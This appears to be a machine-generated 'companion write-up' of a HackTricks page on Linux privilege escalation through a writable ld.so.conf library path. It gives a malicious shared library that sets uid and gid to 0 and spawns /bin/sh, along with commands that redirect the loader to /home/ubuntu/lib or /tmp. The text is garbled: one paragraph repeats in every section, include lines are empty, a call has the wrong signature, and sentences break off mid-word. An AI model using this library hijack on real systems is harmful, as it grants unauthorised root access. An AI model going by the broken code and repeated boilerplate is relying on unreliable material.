# ld.so privesc exploit example

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-121B575930F3FC12`
> Repository: shishirsub10/hacktricks
> Original path: linux-hardening/privilege-escalation/ld.so.conf-example.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/linux-hardening/privilege-escalation/ld.so.conf-example.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

In the following section you can find the code of the files we are going to use to prepare the environment {% tabs %} {% tab title="sharedvuln.c" %} {% tab title="libcustom.h" %} {% tab title="libcustom.c" %} {% endtabs %} 1. Create those files in your machine in the same folder 2. Compile the library: gcc -shared -o libcustom.so -fPIC libcustom.c 3. Copy libcustom.so to /usr/lib: sudo cp libcustom.so /usr/lib (root privs) 4. Compile the executable: gcc sharedvuln.c -o sharedvuln -lcustom

## Concept

In the following section you can find the code of the files we are going to use to prepare the environment {% tabs %} {% tab title="sharedvuln.c" %} {% tab title="libcustom.h" %} {% tab title="libcustom.c" %} {% endtabs %} 1. Create those files in your machine in the same folder 2. Compile the library: gcc -shared -o libcustom.so -fPIC libcustom.c 3. Copy libcustom.so to /usr/lib: sudo cp libcustom.so /usr/lib (root privs) 4. Compile the executable: gcc sharedvuln.c -o sharedvuln -lcustom

## Objective

Reproduce the documented solution for ld.so privesc exploit example and recover the flag.

## Prerequisites

- In the following section you can find the code of the files we are going to use to prepare the environment {% tabs %} {% tab title="sharedvuln.c" %} {% tab title="libcustom.h" %} {% tab title="libcustom.c" %} {% endtabs %} 1. Create those files in your machine in the same folder 2. Compile the library: gcc -shared -o libcustom.so -fPIC libcustom.c 3. Copy libcustom.so to /usr/lib: sudo cp libcusto

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Prepare the environment
- Prepare the environment (command 2)
- Prepare the environment (command 3)
- Check the environment

## Tools

file

## Phases

### analysis: Prepare the environment

In the following section you can find the code of the files we are going to use to prepare the environment {% tabs %} {% tab title="sharedvuln.c" %} {% tab title="libcustom.h" %} {% tab title="libcustom.c" %} {% endtabs %} 1. Create those files in your machine in the same folder 2. Compile the library: gcc -shared -o libcustom.so -fPIC libcustom.c 3. Copy libcustom.so to /usr/lib: sudo cp libcustom.so /usr/lib (root privs) 4. Compile the executable: gcc sharedvuln.c -o sharedvuln -lcustom

```c
#include 
#include "libcustom.h"

int main(){
    printf("Welcome to my amazing application!\n");
    vuln_func();
    return 0;
}
```

### analysis: Prepare the environment (command 2)

In the following section you can find the code of the files we are going to use to prepare the environment {% tabs %} {% tab title="sharedvuln.c" %} {% tab title="libcustom.h" %} {% tab title="libcustom.c" %} {% endtabs %} 1. Create those files in your machine in the same folder 2. Compile the library: gcc -shared -o libcustom.so -fPIC libcustom.c 3. Copy libcustom.so to /usr/lib: sudo cp libcustom.so /usr/lib (root privs) 4. Compile the executable: gcc sharedvuln.c -o sharedvuln -lcustom

```c
#include 

void vuln_func();
```

### analysis: Prepare the environment (command 3)

In the following section you can find the code of the files we are going to use to prepare the environment {% tabs %} {% tab title="sharedvuln.c" %} {% tab title="libcustom.h" %} {% tab title="libcustom.c" %} {% endtabs %} 1. Create those files in your machine in the same folder 2. Compile the library: gcc -shared -o libcustom.so -fPIC libcustom.c 3. Copy libcustom.so to /usr/lib: sudo cp libcustom.so /usr/lib (root privs) 4. Compile the executable: gcc sharedvuln.c -o sharedvuln -lcustom

```c
#include 

void vuln_func()
{
    puts("Hi");
}
```

### analysis: Check the environment

Check that _libcustom.so_ is being loaded from _/usr/lib_ and that you can execute the binary.

Documented artifact:
$ ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007ffc9a1f7000)
	libcustom.so => /usr/lib/libcustom.so (0x00007fb27ff4d000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007fb27fb83000)
	/lib64/ld-linux-x86-64.so.2 (0x00007fb28014f000)
	
$ ./sharedvuln 
Welcome to my amazing application!
Hi

### exploitation: Exploit

In this scenario we are going to suppose that someone has created a vulnerable entry inside a file in _/etc/ld.so.conf/_: The vulnerable folder is _/home/ubuntu/lib_ (where we have writable access).\ Download and compile the following code inside that path: Now that we have created the malicious libcustom library inside the misconfigured path, we need to wait for a reboot or for the root user to execute ldconfig (_in case you can execute this binary as sudo or it has the suid bit you will be abl

```bash
sudo echo "/home/ubuntu/lib" > /etc/ld.so.conf.d/privesc.conf
```

### exploitation: Exploit (command 2)

In this scenario we are going to suppose that someone has created a vulnerable entry inside a file in _/etc/ld.so.conf/_: The vulnerable folder is _/home/ubuntu/lib_ (where we have writable access).\ Download and compile the following code inside that path: Now that we have created the malicious libcustom library inside the misconfigured path, we need to wait for a reboot or for the root user to execute ldconfig (_in case you can execute this binary as sudo or it has the suid bit you will be abl

```c
//gcc -shared -o libcustom.so -fPIC libcustom.c

#include 
#include 
#include 

void vuln_func(){
    setuid(0);
    setgid(0);
    printf("I'm the bad library\n");
    system("/bin/sh",NULL,NULL);
}
```

### exploitation: Exploit (command 3)

In this scenario we are going to suppose that someone has created a vulnerable entry inside a file in _/etc/ld.so.conf/_: The vulnerable folder is _/home/ubuntu/lib_ (where we have writable access).\ Download and compile the following code inside that path: Now that we have created the malicious libcustom library inside the misconfigured path, we need to wait for a reboot or for the root user to execute ldconfig (_in case you can execute this binary as sudo or it has the suid bit you will be abl

```c
$ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007ffeee766000)
	libcustom.so => /home/ubuntu/lib/libcustom.so (0x00007f3f27c1a000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007f3f27850000)
	/lib64/ld-linux-x86-64.so.2 (0x00007f3f27e1c000)
```

### exploitation: Exploit 2

Suppose you have sudo privileges over ldconfig.\ You can indicate ldconfig where to load the conf files from, so we can take advantage of it to make ldconfig load arbitrary folders.\ So, lets create the files and folders needed to load "/tmp": Now, as indicated in the previous exploit, create the malicious library inside /tmp.\ And finally, lets load the path and check where is the binary loading the library from: As you can see, having sudo privileges over ldconfig you can exploit the same vuln

```bash
cd /tmp
echo "include /tmp/conf/*" > fake.ld.so.conf
echo "/tmp" > conf/evil.conf
```

### exploitation: Exploit 2 (command 2)

Suppose you have sudo privileges over ldconfig.\ You can indicate ldconfig where to load the conf files from, so we can take advantage of it to make ldconfig load arbitrary folders.\ So, lets create the files and folders needed to load "/tmp": Now, as indicated in the previous exploit, create the malicious library inside /tmp.\ And finally, lets load the path and check where is the binary loading the library from: As you can see, having sudo privileges over ldconfig you can exploit the same vuln

```bash
ldconfig -f fake.ld.so.conf

ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007fffa2dde000)
	libcustom.so => /tmp/libcustom.so (0x00007fcb07756000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007fcb0738c000)
	/lib64/ld-linux-x86-64.so.2 (0x00007fcb07958000)
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `linux-hardening/privilege-escalation/ld.so.conf-example.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/linux-hardening/privilege-escalation/ld.so.conf-example.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
